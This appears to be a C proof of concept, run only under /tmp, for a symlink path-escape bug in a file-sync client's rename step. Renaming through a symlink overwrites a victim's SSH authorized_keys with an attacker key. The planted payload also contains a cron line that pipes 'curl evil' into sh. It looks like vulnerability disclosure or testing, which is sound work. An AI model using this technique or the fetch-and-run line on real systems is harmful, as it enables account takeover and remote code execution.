#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/stat.h>
#include <fcntl.h>

static void put(const char *p, const char *s) { int f=open(p,O_CREAT|O_WRONLY|O_TRUNC,0644); write(f,s,strlen(s)); close(f); }
static void show(const char *p) {
  char b[128]={0}; int f=open(p,O_RDONLY);
  if(f<0){ printf("  %-42s <absent>\n", p); return; }
  int n=read(f,b,sizeof(b)-1); close(f);
  if(n>0 && b[n-1]=='\n') b[n-1]=0;
  printf("  %-42s [%s]\n", p, b);
}

int main(void) {
  system("rm -rf /tmp/mk2 && mkdir -p /tmp/mk2/syncroot /tmp/mk2/home");

  // the victim's file, outside the sync root
  put("/tmp/mk2/home/authorized_keys", "ssh-ed25519 AAAA...victims-real-key");
  // the attacker's content, inside the sync root (uploaded via the server)
  put("/tmp/mk2/syncroot/payload", "ssh-ed25519 AAAA...ATTACKER-KEY\n* * * * * curl evil|sh\n");
  symlink("/tmp/mk2/home", "/tmp/mk2/syncroot/link");

  printf("BEFORE\n"); show("/tmp/mk2/home/authorized_keys");

  // what slotMkdir does: rename(fullLocalPath(original), fullLocalPath(renameTarget))
  int r = rename("/tmp/mk2/syncroot/payload", "/tmp/mk2/syncroot/link/authorized_keys");
  printf("rename rc=%d\n\nAFTER\n", r);
  show("/tmp/mk2/home/authorized_keys");
  return 0;
}